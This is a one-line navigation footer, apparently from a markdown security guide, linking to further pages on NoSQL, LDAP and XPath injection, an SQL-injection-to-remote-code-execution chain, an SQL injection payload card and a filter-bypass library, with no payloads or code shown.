**Next:** [02 NoSQL, LDAP, XPath injection](02-nosql-ldap-xpath.md) · [Chains: SQLi → RCE](../chains/03-sqli-to-rce.md) · [Payload card](../payloads/sqli.md) · [Bypass library](../bypass/00-waf-filter-bypass.md)
